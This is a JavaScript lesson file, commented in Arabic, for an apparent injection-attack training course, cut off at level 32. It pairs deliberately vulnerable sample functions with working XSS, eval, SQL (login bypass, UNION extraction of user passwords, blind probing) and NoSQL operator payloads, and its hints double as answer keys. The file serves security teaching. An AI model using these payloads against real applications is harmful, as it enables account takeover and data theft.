import { RE } from './fundamentals.js';

/* ============ الفريق الأحمر: 50 مستوى في هجمات الحقن (محاكاة آمنة بالكامل) ============ */
const RED_CATEGORIES = [
  {id:1, name:"XSS في سياق النص (Reflected)", range:[1,5]},
  {id:2, name:"XSS في سياق الخصائص (Attribute)", range:[6,10]},
  {id:3, name:"XSS عبر الـDOM مباشرة", range:[11,15]},
  {id:4, name:"XSS المخزَّن (Stored)", range:[16,20]},
  {id:5, name:"حقن الأكواد (eval/Function)", range:[21,25]},
  {id:6, name:"حقن SQL (محاكاة)", range:[26,30]},
  {id:7, name:"حقن NoSQL (محاكاة)", range:[31,35]},
  {id:8, name:"حقن الأوامر (محاكاة)", range:[36,40]},
  {id:9, name:"تسميم النموذج الأولي Prototype Pollution", range:[41,45]},
  {id:10, name:"حقن الترويسات HTTP/CRLF", range:[46,50]},
];
function redCategoryOf(id){ return RED_CATEGORIES.find(c => id >= c.range[0] && id <= c.range[1]); }
function RL(id, title, explain, note, scenario, challenge, starter, hint, checks){
  return {id, cat:redCategoryOf(id).id, title, ex:explain, note, scenario, ch:challenge, starter, hint, checks};
}

const RED_LESSONS = [

RL(1,"XSS انعكاسي أساسي",
"عندما يعرض تطبيق ويب مدخلات المستخدم مباشرة داخل الصفحة دون تعقيم (عبر innerHTML مثلًا)، يمكن حقن وسم <script> ينفَّذ في متصفح أي زائر.",
"هذا أشهر وأبسط أشكال XSS، ويُسمى 'انعكاسي' لأن المدخل الخبيث يُعاد (ينعكس) فورًا في نفس الاستجابة دون تخزين.",
`function renderSearch(query) {
  // محاكاة: يضع query داخل innerHTML مباشرة دون تعقيم
  return \`<div>Results for: \${query}</div>\`;
}`,
"اكتب في المتغير payload نصًا يحتوي وسم <script> يحقن استدعاء alert('XSS') بحيث يظهر ضمن ناتج renderSearch عند تمريره.",
`// اكتب payload بحيث يحتوي على <script>alert('XSS')<\/script>
let payload = "";
`,
"payload = \"<script>alert('XSS')<\/script>\";",
[RE('<script>','','يحتوي وسم <script>'), RE('alert\\(','','يستدعي alert داخل الحقن')]),

RL(2,"تجاوز فلتر بسيط لكلمة script",
"بعض الأنظمة الساذجة تحاول الحماية بحذف كلمة 'script' فقط من المدخل، لكن هذا لا يمنع استخدام وسوم HTML أخرى تُنفّذ جافاسكريبت مثل onerror.",
"وسم <img> بخاصية onerror ينفّذ الكود عند فشل تحميل الصورة — وهذا يحدث فورًا إن كان مصدر الصورة src غير صالح مثل src=x.",
`function filterScript(input) {
  return input.replace(/script/gi, ""); // فلتر ساذج يحذف كلمة script فقط
}`,
"اكتب payload لا يحتوي كلمة 'script' إطلاقًا لكنه ينفّذ alert(1) عبر وسم <img> وonerror.",
`// اكتب payload يستخدم <img onerror=...> بدل <script>
let payload = "";
`,
'payload = \'<img src=x onerror="alert(1)">\';',
[RE('<img','','يستخدم وسم img'), RE('onerror','','يستخدم خاصية onerror')]),

RL(3,"XSS عبر وسم svg",
"وسوم HTML كثيرة تدعم خصائص أحداث تنفّذ جافاسكريبت، مثل onload في <svg> أو <body>، وليس فقط onerror في <img>.",
"معرفة عدة وسوم بديلة (img, svg, body, iframe...) مهمة لأن فلاتر الحماية الضعيفة غالبًا تحظر وسمًا واحدًا فقط وتنسى الباقي.",
`function filterImgTag(input) {
  return input.replace(/<img/gi, ""); // يحظر img فقط
}`,
"اكتب payload يتجاوز فلتر filterImgTag باستخدام <svg onload=...> بدل <img>.",
`// استخدم <svg onload=...> بدل <img>
let payload = "";
`,
'payload = \'<svg onload="alert(1)">\';',
[RE('<svg','','يستخدم وسم svg'), RE('onload','','يستخدم خاصية onload')]),

RL(4,"تجاوز الفلتر بتغيير حالة الأحرف",
"بعض الفلاتر تبحث عن كلمة 'script' بحالة أحرف محددة فقط (حساسة لحالة الأحرف)، بينما HTML لا يفرّق بين الأحرف الكبيرة والصغيرة في أسماء الوسوم.",
"<ScRiPt> يعمل بنفس فعالية <script> في أي متصفح حقيقي، لأن محلل HTML يتجاهل حالة الأحرف تمامًا في أسماء الوسوم.",
`function filterLowercaseScript(input) {
  return input.replace(/<script>/g, ""); // يحظر الحالة الصغيرة فقط دون flag i
}`,
"اكتب payload يحتوي وسم script بحروف كبيرة (ScRiPt) لتجاوز الفلتر الحساس لحالة الأحرف.",
`// استخدم <ScRiPt> بحروف مُبدَّلة الحالة
let payload = "";
`,
"payload = \"<ScRiPt>alert(1)<\/ScRiPt>\";",
[RE('<[sS][cC][rR][iI][pP][tT]>','','يستخدم وسم script بحالة أحرف مبدَّلة')]),

RL(5,"XSS عبر ترميز الأحرف",
"يمكن أحيانًا تجاوز فلاتر تبحث عن الأقواس < > الحرفية باستخدام كيانات HTML المُرمَّزة (HTML Entities) مثل &lt; و&gt; التي يفسّرها المتصفح كوسوم فعلية في سياقات معينة.",
"هذه التقنية تعمل فقط في سياقات محددة (مثل عندما يُعاد فك ترميز القيمة قبل عرضها)، وليست عامة الاستخدام في كل مكان.",
`function containsAngleBrackets(input) {
  return input.includes("<") || input.includes(">"); // فحص سطحي جدًا
}`,
"اكتب payload يستخدم &lt; و&gt; بدل < و> مباشرة (سيُفسَّر كوسم فعلي إن أُعيد فك ترميزه من قبل الخادم لاحقًا).",
`// استخدم &lt;script&gt; بدل <script> مباشرة
let payload = "";
`,
'payload = "&lt;script&gt;alert(1)&lt;/script&gt;";',
[RE('&lt;','','يستخدم الترميز &lt;'), RE('&gt;','','يستخدم الترميز &gt;')]),

RL(6,"كسر سياق خاصية HTML بعلامات مزدوجة",
"عندما يُدرَج مدخل المستخدم داخل خاصية HTML بين علامتي تنصيص مزدوجة \" \"، يمكن إغلاق الخاصية مبكرًا بنفس العلامة ثم إضافة كود خبيث.",
"سياق الخاصية (Attribute Context) مختلف تمامًا عن سياق النص العادي؛ الحقن هنا يجب أن 'يكسر' بنية الخاصية أولًا قبل إدراج أي كود.",
`function renderInput(value) {
  // محاكاة: <input type="text" value="VALUE_HERE">
  return \`<input type="text" value="\${value}">\`;
}`,
"اكتب payload يغلق علامة التنصيص \" أولًا، ثم يضيف خاصية onfocus أو onmouseover تنفّذ alert(1).",
`// أغلق علامة التنصيص " أولًا ثم أضف onfocus أو onmouseover
let payload = "";
`,
'payload = \'" onfocus="alert(1)" autofocus="\';',
[RE('[\'"]\\s*on(focus|mouseover|error)\\s*=','','يغلق الخاصية بعلامة تنصيص ويضيف معالج حدث جديد'), RE('alert\\(','','يستدعي alert')]),

RL(7,"كسر سياق خاصية بعلامة مفردة",
"إن كانت الخاصية محاطة بعلامة تنصيص مفردة ' بدل مزدوجة \"، فإن استخدام \" لن يُغلقها؛ يجب استخدام نفس نوع العلامة تمامًا.",
"التعرّف بدقة على نوع علامة التنصيص المستخدمة فعليًا في الصفحة الهدف خطوة أساسية قبل أي محاولة كسر سياق.",
`function renderInputSingle(value) {
  // محاكاة: <input type='text' value='VALUE_HERE'>
  return \`<input type='text' value='\${value}'>\`;
}`,
"اكتب payload يغلق علامة التنصيص المفردة ' أولًا، ثم يضيف onmouseover يحتوي alert(1).",
`// أغلق علامة التنصيص المفردة ' أولًا
let payload = "";
`,
"payload = \"' onmouseover='alert(1)\";",
[RE("'\\s*onmouseover\\s*=",'','يغلق الخاصية بعلامة مفردة ويضيف onmouseover'), RE('alert\\(','','يستدعي alert')]),

RL(8,"XSS في خاصية href غير محمية",
"إن كان تطبيق ما يُدرج قيمة مستخدم مباشرة في href دون تحقق، يمكن استخدام مخطط javascript: بدل رابط عادي لتنفيذ كود عند النقر.",
"روابط javascript: تُنفَّذ فورًا عند النقر عليها دون الحاجة لأي وسم <script>، وهي شكل شائع من XSS في الروابط.",
`function renderLink(url) {
  return \`<a href="\${url}">Click here</a>\`;
}`,
"اكتب payload يستخدم javascript: كقيمة كاملة لخاصية href لتنفيذ alert(1) عند النقر.",
`// استخدم javascript: بدل رابط عادي
let payload = "";
`,
'payload = "javascript:alert(1)";',
[RE('javascript:','','يستخدم مخطط javascript:'), RE('alert\\(','','يستدعي alert')]),

RL(9,"XSS بدون علامات تنصيص إطلاقًا",
"إن كانت الخاصية غير محاطة بأي علامة تنصيص أصلًا في HTML الناتج (خطأ برمجي شائع)، فإن مجرد وجود مسافة كافٍ لإدراج خاصية جديدة كاملة.",
"عدم استخدام أي علامة تنصيص حول قيم الخصائص هو أضعف نمط ممكن، ويجعل الحقن أسهل بكثير من أي سياق آخر.",
`function renderUnquoted(value) {
  // محاكاة: <input type=text value=VALUE_HERE>
  return \`<input type=text value=\${value}>\`;
}`,
"اكتب payload يبدأ بمسافة ثم يضيف onmouseover=alert(1) كخاصية جديدة كاملة دون أي علامات تنصيص.",
`// ابدأ بمسافة ثم أضف onmouseover=alert(1) بدون أي تنصيص
let payload = "";
`,
'payload = " onmouseover=alert(1)";',
[RE('\\s+onmouseover=alert\\(','','يفصل خاصية جديدة بمسافة دون أي تنصيص')]),

RL(10,"تجاوز فلتر يحظر علامات التنصيص",
"إن كان الفلتر يحذف كل علامات التنصيص ' و\" من المدخل، يمكن أحيانًا الاعتماد على سياق بدون تنصيص كما في الدرس السابق بدل محاولة تضمين أي تنصيص.",
"معرفة أن هناك أكثر من نوع علامة تنصيص في جافاسكريبت (', \", `) قد تفتح مسارات تجاوز غير متوقعة لفلاتر ساذجة تحظر نوعًا واحدًا فقط.",
`function stripQuotes(input) {
  return input.replace(/['"]/g, ""); // يحذف ' و" فقط، وينسى الفاصلة العكسية
}`,
"اكتب payload خالٍ تمامًا من علامتي ' و\" (استخدم مسافة لفصل onmouseover=alert(1) كما تعلمت سابقًا).",
`// اكتب payload بدون ' أو " إطلاقًا
let payload = "";
`,
'payload = " onmouseover=alert(1)";',
[RE('onmouseover=alert\\(','','يضيف الخاصية بشكل صحيح دون تنصيص')]),

RL(11,"XSS عبر DOM باستخدام location.hash",
"الحقن عبر DOM يحدث بالكامل داخل المتصفح دون إرسال أي بيانات للخادم؛ location.hash (الجزء بعد # في الرابط) قيمة يتحكم بها المهاجم بالكامل عبر الرابط نفسه.",
"XSS من نوع DOM-based خطير لأنه لا يظهر أبدًا في سجلات الخادم، إذ لا تُرسَل قيمة location.hash للخادم إطلاقًا في الطلب.",
`function renderFromHash(hash) {
  // محاكاة: document.getElementById('x').innerHTML = hash
  return \`<div id="x">\${hash}</div>\`;
}`,
"تخيّل أن location.hash تساوي payload الذي ستكتبه. اكتب فيه وسم img مع onerror ينفّذ alert(document.domain).",
`// اكتب payload يحاكي location.hash خبيثًا
let payload = "";
`,
'payload = \'<img src=x onerror="alert(document.domain)">\';',
[RE('<img','','يستخدم وسم img'), RE('onerror','','يستخدم onerror'), RE('document\\.domain','','يستدعي document.domain')]),

RL(12,"XSS عبر document.write",
"document.write() تكتب HTML مباشرة في الصفحة الحالية أثناء التحميل؛ استخدامها مع بيانات غير موثوقة (مثل معامل من الرابط) يفتح ثغرة DOM-XSS كلاسيكية.",
"document.write() قديمة وخطرة أمنيًا وأداءً على حد سواء، وتُستبدل في الكود الحديث بطرق DOM آمنة مثل createElement وtextContent.",
`function unsafeWrite(param) {
  // محاكاة: document.write('<div>' + param + '</div>')
  return \`<div>\${param}</div>\`;
}`,
"اكتب payload يغلق وسم <div> المحيط أولًا ثم يضيف <script>alert(1)<\/script>.",
`// أغلق الوسم المحيط ثم أضف script
let payload = "";
`,
'payload = "</div><script>alert(1)<\/script>";',
[RE('</div>','','يغلق الوسم المحيط أولًا'), RE('<script>alert\\(1\\)<\/script>','','يضيف script جديد بعده')]),

RL(13,"XSS عبر decodeURIComponent",
"إن كان تطبيق ما يقرأ معامل رابط، يفك ترميزه عبر decodeURIComponent، ثم يدرجه في الصفحة دون تعقيم، يمكن للمهاجم ترميز الحقن في الرابط نفسه لتجاوز فلاتر سطحية.",
"الترميز في الرابط %3Cscript%3E يظهر بريئًا في نظرة سريعة على الرابط، لكنه يتحول لوسم <script> فعلي فور فك الترميز داخل الصفحة.",
`function renderParam(encodedParam) {
  const decoded = decodeURIComponent(encodedParam);
  return \`<div>\${decoded}</div>\`;
}`,
"اكتب payload بصيغة مُرمَّزة (Percent-encoding) لنص <script>alert(1)<\/script>.",
`// اكتب payload كنص مُرمَّز percent-encoding لـ <script>alert(1)<\/script>
let payload = "";
`,
'payload = "%3Cscript%3Ealert(1)%3C%2Fscript%3E";',
[RE('%3C','i','يحتوي على الترميز %3C'), RE('%3E','i','يحتوي على الترميز %3E')]),

RL(14,"XSS عبر postMessage غير المُتحقَّق منه",
"postMessage() تسمح بتواصل آمن بين نوافذ/إطارات مختلفة، لكن استخدام بياناتها مباشرة (event.data) دون التحقق من المصدر (event.origin) يفتح الباب لأي موقع لحقن بيانات خبيثة.",
"التحقق من event.origin قبل الوثوق ببيانات أي رسالة postMessage خطوة أمنية إلزامية تمامًا، وتجاهلها من أشهر أخطاء تطبيقات الويب الحديثة.",
`function handleMessage(eventData) {
  // محاكاة: بدون فحص origin، تُدرَج eventData مباشرة
  return \`<div>\${eventData}</div>\`;
}`,
"تخيّل أن eventData هو payload الذي تكتبه من نافذة خبيثة. اكتب فيه وسم img/onerror ينفّذ alert(1).",
`// اكتب payload خبيثًا يحاكي بيانات postMessage غير موثوقة
let payload = "";
`,
'payload = \'<img src=x onerror="alert(1)">\';',
[RE('<img','','يستخدم وسم img'), RE('onerror','','يستخدم onerror')]),

RL(15,"XSS عبر href مع innerHTML مدمج",
"سياق أكثر تعقيدًا يجمع بين وسم كامل غير مُعقَّم ينتهي بخاصية href غير محمية أيضًا — الفهم الجيد للسياق (وسم كامل أم خاصية فقط) يحدد شكل الحقن المناسب.",
"في هذا السيناريو المدخل بأكمله (وليس قيمة واحدة فقط) غير موثوق، مما يمنح مرونة أكبر لصياغة حقن متعدد الأشكال.",
`function renderRawTag(rawHtml) {
  return \`<div>\${rawHtml}</div>\`;
}`,
"اكتب payload يحتوي وسم <a> كامل بخاصية href تستخدم javascript: مع نص قابل للنقر.",
`// اكتب وسم <a> كامل بخاصية href تستخدم javascript:
let payload = "";
`,
'payload = \'<a href="javascript:alert(1)">Click</a>\';',
[RE('<a\\s+href="javascript:','','وسم a كامل بخاصية href خبيثة'), RE('alert\\(','','يستدعي alert')]),

RL(16,"XSS مخزَّن أساسي",
"XSS المخزَّن (Stored) يحدث عندما يُخزَّن المدخل الخبيث في قاعدة بيانات أو ملف (مثل تعليق في منتدى)، ثم يُعرَض لاحقًا لكل من يزور تلك الصفحة دون تعقيم.",
"XSS المخزَّن أخطر بكثير من الانعكاسي، لأنه يصيب كل زائر للصفحة تلقائيًا دون الحاجة لخداعه بالنقر على رابط خاص.",
`const commentsDb = [];
function postComment(text) {
  commentsDb.push(text); // تخزين بدون أي تعقيم
}
function renderComments() {
  return commentsDb.map(c => \`<p>\${c}</p>\`).join("");
}`,
"اكتب payload يحتوي وسم script، ثم استدعِ postComment(payload) لمحاكاة تخزينه في قاعدة البيانات.",
`// اكتب payload يحتوي <script> ثم استدعِ postComment(payload)
let payload = "";
`,
"payload = \"<script>alert('stored')<\/script>\";\npostComment(payload);",
[RE('<script>','','يحتوي وسم script'), RE('postComment\\(\\s*payload\\s*\\)','','استدعاء postComment بالحمولة')]),

RL(17,"XSS مخزَّن يستهدف كل الزوار",
"بمجرد تخزين الحمولة الخبيثة، فإنها تُنفَّذ تلقائيًا في متصفح كل شخص يفتح الصفحة المتأثرة، دون أي تفاعل إضافي من المهاجم.",
"هذا يعني أن التأثير يتضاعف مع عدد الزوار — تعليق واحد خبيث في صفحة شائعة قد يصيب آلاف المستخدمين دون علمهم.",
`const postsDb = [{id:1, content:"Hello world"}];
function addPost(content) { postsDb.push({id: postsDb.length+1, content}); }
function renderAllPosts() {
  return postsDb.map(p => \`<div>\${p.content}</div>\`).join("");
}`,
"أضف منشورًا جديدًا عبر addPost() يحتوي على وسم svg/onload ينفّذ alert مع رسالة.",
`// أضف منشورًا خبيثًا عبر addPost()
let payload = "";
`,
"payload = '<svg onload=\"alert(1)\">';\naddPost(payload);",
[RE('<svg','','يستخدم وسم svg'), RE('addPost\\(','','استدعاء addPost')]),

RL(18,"XSS مخزَّن يستهدف لوحة تحكم المشرف",
"من أخطر سيناريوهات XSS المخزَّن استهداف صفحات يراها المشرفون فقط (لوحة تحكم، تقارير الأخطاء المُرسَلة من المستخدمين)، لأن صلاحيات المشرف تجعل سرقة جلسته أشد خطورة بكثير.",
"يهدف المهاجم غالبًا في هذا السيناريو لسرقة جلسة المشرف (session) بدل مجرد إظهار alert بسيطة كما في الأمثلة التعليمية.",
`const supportTickets = [];
function submitTicket(message) { supportTickets.push(message); }
function renderTicketsForAdmin() {
  return supportTickets.map(t => \`<li>\${t}</li>\`).join("");
}`,
"اكتب payload يحاكي محاولة الوصول لـ document.cookie (محاكاة آمنة عبر alert فقط)، ثم أرسله عبر submitTicket().",
`// اكتب payload يحاكي سرقة الجلسة (alert فقط) ثم submitTicket(payload)
let payload = "";
`,
'payload = \'<img src=x onerror="alert(document.cookie)">\';\nsubmitTicket(payload);',
[RE('document\\.cookie','','يحاكي الوصول لـ document.cookie'), RE('submitTicket\\(','','استدعاء submitTicket')]),

RL(19,"تجاوز فلتر يحذف وسوم script فقط عند التخزين",
"فلتر يحذف <script> فقط عند الحفظ لا يحمي من XSS المخزَّن إن كان يسمح بوسوم أخرى تحمل معالجات أحداث، تمامًا كما في السياق الانعكاسي.",
"نفس تقنيات التجاوز (img/onerror، svg/onload) تعمل بنفس الفعالية في سياق التخزين، لأن المشكلة الجوهرية (عدم التعقيم) واحدة في الحالتين.",
`function sanitizeStored(input) {
  return input.replace(/<script.*?<\\/script>/gi, ""); // يحذف script فقط
}
const db = [];
function save(text) { db.push(sanitizeStored(text)); }`,
"اكتب payload لا يحتوي وسم script إطلاقًا لكنه ينفّذ الكود عبر img/onerror، ثم احفظه عبر save().",
`// اكتب payload بدون script ثم save(payload)
let payload = "";
`,
'payload = \'<img src=x onerror="alert(1)">\';\nsave(payload);',
[RE('<img','','يستخدم img بدل script'), RE('save\\(','','استدعاء save')]),

RL(20,"XSS مخزَّن متعدد المراحل",
"أحيانًا يحتاج المهاجم تخزين حمولة في مكان (مثل اسم مستخدم) تُعرَض لاحقًا في سياق مختلف تمامًا (مثل قائمة 'آخر الزوار' في صفحة أخرى) لا يتوقعه مطوّر تلك الصفحة الثانية.",
"هذا النمط يوضح أهمية تعقيم أي بيانات معروضة في أي مكان بالتطبيق، حتى لو بدت 'موثوقة' لأنها قادمة من قاعدة بياناتك الخاصة.",
`const users = {};
function registerUsername(name) { users[name] = { visits: 0 }; }
function renderRecentVisitors(names) {
  return names.map(n => \`<span>\${n}</span>\`).join(", ");
}`,
"سجّل اسم مستخدم خبيث عبر registerUsername() يحتوي وسم img/onerror، بحيث يُعرَض لاحقًا في صفحة 'آخر الزوار'.",
`// سجّل اسم مستخدم خبيث
let payload = "";
`,
'payload = \'<img src=x onerror="alert(1)">\';\nregisterUsername(payload);',
[RE('<img','','يستخدم img'), RE('registerUsername\\(','','استدعاء registerUsername')]),

RL(21,"حقن كود أساسي عبر eval",
"eval() تُنفّذ أي نص كأنه كود جافاسكريبت حقيقي؛ إن كان النص الممرَّر لها قادمًا (ولو جزئيًا) من مستخدم غير موثوق، فهذا حقن كود كامل (Code Injection).",
"حقن الكود أخطر من XSS العادي لأنه يمنح المهاجم تنفيذ أي منطق برمجي كامل، وليس فقط عرض محتوى في الصفحة.",
`function calculate(userExpression) {
  return eval(userExpression); // خطر جسيم: eval على مدخل مستخدم مباشرة
}`,
"اكتب payload كنص حسابي يبدو بريئًا لكنه يحتوي أيضًا استدعاء alert(1) عبر عامل الفاصلة في جافاسكريبت.",
`// اكتب payload يحتوي عملية حسابية واستدعاء alert معًا مفصولين بفاصلة
let payload = "";
`,
'payload = "1+1, alert(1)";',
[RE('alert\\(','','يستدعي alert داخل التعبير'), RE(',','','يستخدم عامل الفاصلة لدمج عملية إضافية')]),

RL(22,"حقن عبر Function constructor",
"new Function(str) تعمل بشكل مشابه جدًا لـeval() من الناحية الأمنية — أي نص يُمرَّر لها يُنفَّذ كجسم دالة جافاسكريبت حقيقي.",
"بعض المطورين يعتقدون خطأً أن Function constructor 'أأمن' من eval لأنها تبدو 'أرسمية'، لكنها في الحقيقة تحمل نفس المخاطر الجوهرية.",
`function buildHandler(userCode) {
  const fn = new Function(userCode); // نفس خطورة eval تمامًا
  return fn();
}`,
"اكتب payload كنص يمثّل جسم دالة كامل ينفّذ return alert(1)؛ عند تمريره لـnew Function سيُنفَّذ عند استدعاء fn().",
`// اكتب payload كنص جسم دالة كامل
let payload = "";
`,
'payload = "return alert(1);";',
[RE('alert\\(','','يستدعي alert'), RE('return','','يستخدم return داخل جسم الدالة')]),

RL(23,"حقن عبر setTimeout بنص مباشر",
"setTimeout(codeString, ms) تدعم تمرير نص مباشرة (بدل دالة) ليُنفَّذ لاحقًا، وهذا النص يُعامَل داخليًا مثل eval تمامًا — نمط قديم لكنه لا يزال يعمل.",
"تمرير دالة حقيقية بدل نص لـsetTimeout دائمًا أأمن وأوضح، ويجب تفضيله دومًا في الكود الحديث.",
`function delayedRun(userCode) {
  setTimeout(userCode, 0); // نص مباشر بدل دالة — يُعامَل كـeval
}`,
"اكتب payload كنص كود مباشر (وليس دالة) يستدعي alert('delayed injection').",
`// اكتب payload كنص كود جاهز للتنفيذ عبر setTimeout
let payload = "";
`,
"payload = \"alert('delayed injection')\";",
[RE('alert\\(','','يستدعي alert'), RE('delayed injection','','يحتوي نص الرسالة المطلوبة')]),

RL(24,"حقن عبر Template Literal داخل eval",
"إن كان تطبيق يبني نص كود ديناميكيًا عبر Template Literal ثم يمرره لـeval، يمكن للمهاجم كسر سياق الـTemplate نفسه بإدراج تعبير إضافي داخل مدخله.",
"هذا النمط دمج بين خطأين معًا: بناء كود ديناميكي عبر نص، ثم تنفيذه بـeval — وكلاهما يجب تجنبه في التصميم الآمن من الأساس.",
`function runFormula(varName) {
  const code = \`let x = 5; console.log(\${varName});\`;
  return eval(code);
}`,
"اكتب payload يكسر سياق التعبير x ليضيف استدعاء alert(1) أيضًا داخل نفس السطر عبر عامل الفاصلة.",
`// اكتب payload يضيف alert(1) عبر عامل الفاصلة بجانب المتغير x
let payload = "";
`,
'payload = "x, alert(1)";',
[RE('alert\\(','','يستدعي alert'), RE('x\\s*,','','يستخدم عامل الفاصلة بعد x')]),

RL(25,"حقن عبر JSON.parse مع دالة reviver خبيثة",
"الوسيط الثاني لـJSON.parse (reviver) هو دالة تُستدعى لكل قيمة أثناء التحليل؛ إن كانت هذه الدالة نفسها مبنية من نص مستخدم (نادر لكنه ممكن)، فهذا حقن كود عبر مسار غير متوقع.",
"هذا سيناريو متقدم ونادر نسبيًا، لكنه يوضح أن أي مكان يقبل 'دالة مبنية من نص' في نظامك هو نقطة خطر محتملة يجب مراجعتها بعناية.",
`function parseWithCustomLogic(jsonText, reviverCode) {
  const reviver = new Function("key", "value", reviverCode);
  return JSON.parse(jsonText, reviver);
}`,
"اكتب payload كنص جسم دالة reviver يستدعي alert(1) قبل إرجاع value كما هي.",
`// اكتب جسم دالة reviver يستدعي alert(1) ثم يُعيد value
let payload = "";
`,
'payload = "alert(1); return value;";',
[RE('alert\\(','','يستدعي alert'), RE('return\\s+value','','يُعيد value في النهاية')]),

RL(26,"حقن SQL كلاسيكي: تجاوز شرط تسجيل الدخول",
"عند بناء استعلام SQL بدمج نص مستخدم مباشرة (Concatenation) بدل معاملات مُجهَّزة (Parameterized Query)، يمكن للمهاجم تغيير منطق الاستعلام بالكامل عبر إدخال عادي.",
"' OR '1'='1 حقن كلاسيكي شهير يجعل شرط WHERE صحيحًا دائمًا بغض النظر عن كلمة المرور الفعلية، مما يتجاوز تسجيل الدخول بالكامل.",
`function buildLoginQuery(username, password) {
  // محاكاة: SELECT * FROM users WHERE username='U' AND password='P'
  return \`SELECT * FROM users WHERE username='\${username}' AND password='\${password}'\`;
}`,
"اكتب payload لمتغير password يجعل شرط WHERE صحيحًا دائمًا باستخدام ' OR '1'='1 مع تعليق -- لإلغاء بقية الاستعلام.",
`// اكتب payload يحتوي ' OR '1'='1' ثم -- لإلغاء الباقي
let payload = "";
`,
"payload = \"' OR '1'='1' -- \";",
[RE("OR\\s+'1'='1'",'','يستخدم شرط دائمًا صحيح'), RE('--','','يستخدم تعليق SQL لإلغاء بقية الاستعلام')]),

RL(27,"حقن SQL عبر UNION (مفهوم)",
"UNION SELECT تسمح بدمج نتائج استعلام إضافي مع الاستعلام الأصلي؛ إن استطاع المهاجم حقن UNION SELECT صالح، يمكنه استخراج بيانات من جداول أخرى كليًا.",
"لنجاح حقن UNION، يجب أن يتطابق عدد الأعمدة في الاستعلام المحقون مع عدد أعمدة الاستعلام الأصلي تمامًا، وإلا يفشل الاستعلام بخطأ.",
`function buildProductQuery(id) {
  // محاكاة: SELECT name, price FROM products WHERE id = ID (عمودان)
  return \`SELECT name, price FROM products WHERE id = \${id}\`;
}`,
"اكتب payload رقميًا يبدو بريئًا (مثل 0) متبوعًا بـUNION SELECT يستخرج username وpassword من جدول users (عمودان أيضًا).",
`// اكتب payload UNION SELECT بعمودين مطابقين
let payload = "";
`,
"payload = \"0 UNION SELECT username, password FROM users\";",
[RE('UNION\\s+SELECT','i','يستخدم UNION SELECT'), RE('FROM\\s+users','i','يستهدف جدول users')]),

RL(28,"حقن SQL بتعليق يُسقط بقية الاستعلام",
"إضافة -- في نهاية الحقن تحوّل بقية سطر الاستعلام الأصلي إلى تعليق مُتجاهَل، مما يسمح بحذف أي شروط إضافية يفرضها الكود الأصلي بعد نقطة الحقن.",
"هذه التقنية أساسية جدًا وتُستخدم عمليًا في معظم حقن SQL الناجح، لأنها 'تُسكِت' أي جزء متبقٍ من الاستعلام قد يفشل الحقن.",
`function buildQuery(username) {
  // محاكاة: SELECT * FROM users WHERE username='U' AND active=1
  return \`SELECT * FROM users WHERE username='\${username}' AND active=1\`;
}`,
"اكتب payload لاسم مستخدم يغلق علامة التنصيص ثم يستخدم -- لإسقاط شرط active=1 المتبقي.",
`// أغلق علامة التنصيص ثم استخدم -- لإسقاط الباقي
let payload = "";
`,
"payload = \"admin' -- \";",
[RE("admin'",'','يغلق علامة التنصيص بعد اسم مستخدم admin'), RE('--','','يستخدم تعليق SQL')]),

RL(29,"حقن SQL في حقل رقمي بدون تنصيص",
"إن كان الحقل رقميًا في الاستعلام (بدون علامتي تنصيص حوله في الكود الأصلي)، لا حاجة لإغلاق أي تنصيص أولًا؛ يمكن حقن الكود مباشرة كجزء من التعبير الرقمي.",
"هذا يجعل الحقول الرقمية أسهل استهدافًا أحيانًا من الناحية النحوية، رغم أن نفس مبدأ الحماية (معاملات مُجهَّزة) يحل المشكلة في الحالتين معًا.",
`function buildQueryById(id) {
  // محاكاة: SELECT * FROM products WHERE id = ID (بدون تنصيص لأنه رقم)
  return \`SELECT * FROM products WHERE id = \${id}\`;
}`,
"اكتب payload رقمي الشكل يضيف OR 1=1 مباشرة دون الحاجة لإغلاق أي تنصيص.",
`// اكتب payload يضيف OR 1=1 مباشرة (بدون تنصيص)
let payload = "";
`,
"payload = \"1 OR 1=1\";",
[RE('OR\\s+1=1','i','يستخدم شرط دائمًا صحيح دون تنصيص')]),

RL(30,"حقن SQL أعمى (Boolean-based Blind)",
"في الحقن الأعمى، لا تظهر بيانات الاستعلام مباشرة في الاستجابة؛ بدل ذلك يستنتج المهاجم معلومات بمراقبة اختلاف سلوك التطبيق بين شرط صحيح وشرط خاطئ.",
"يتطلب هذا النوع صبرًا أكبر بكثير من الحقن المباشر، إذ يُستخرَج كل حرف من البيانات السرية عبر عشرات الطلبات المقارنة تباعًا.",
`function buildBlindQuery(id, guessedCondition) {
  // محاكاة: SELECT * FROM products WHERE id=ID AND CONDITION
  return \`SELECT * FROM products WHERE id=\${id} AND \${guessedCondition}\`;
}`,
"اكتب payload لمتغير guessedCondition يختبر إن كان أول حرف من اسم قاعدة البيانات هو 'a' باستخدام SUBSTRING (مفهوميًا فقط).",
`// اكتب شرط اختبار أول حرف من اسم قاعدة البيانات
let payload = "";
`,
"payload = \"SUBSTRING(database(),1,1)='a'\";",
[RE('SUBSTRING\\(','i','يستخدم SUBSTRING لاستخراج حرف واحد'), RE("=\\s*'a'",'','يقارن بحرف محدد')]),

RL(31,"حقن NoSQL: تجاوز باستخدام $ne",
"في قواعد بيانات NoSQL مثل MongoDB، إن قَبِل الخادم كائن JSON مباشرة كقيمة حقل (بدل نص فقط)، يمكن حقن عوامل استعلام خاصة مثل $ne (لا يساوي) بدل قيمة عادية.",
"{password: {$ne: null}} تعني 'كلمة مرور لا تساوي null' — أي شرط صحيح دائمًا تقريبًا، تمامًا بنفس فكرة ' OR '1'='1 في SQL لكن بصياغة مختلفة.",
`function findUser(query) {
  return { matched: query.password && typeof query.password === "object" && "$ne" in query.password };
}`,
"اكتب كائن payload يحتوي password كخاصية تساوي {$ne: null} بدل نص عادي.",
`// اكتب payload ككائن يحتوي $ne بدل نص
let payload = {};
`,
'payload = { username: "admin", password: { "$ne": null } };',
[RE('\\$ne','','يستخدم عامل $ne'), RE('password','','يستهدف حقل password')]),

RL(32,"حقن NoSQL باستخدام $gt",
"$gt (أكبر من) عامل استعلام آخر يمكن حقنه بنفس الطريقة؛ {password: {$gt: ''}} تعني 'كلمة مرور أكبر من نص فارغ' وهو شرط صحيح عمليًا لأي نص غير فارغ.",
"معرفة عدة عوامل NoSQL بديلة مهمة لأن فلاتر الحماية الساذجة قد تحظر عاملًا واحدًا فقط وتنسى الباقي، تمامًا كما في XSS.",
`function findUserGt(query) {
  return { matched: query.password && typeof query.password === "object" && "$gt" in query.password };
}`,
"اكتب كائن payload يحتوي password كخاصية تساوي {$gt: ''} بدل نص عادي.",
`// اكتب payload ككائن يحتوي $gt
let payload = {};
`,
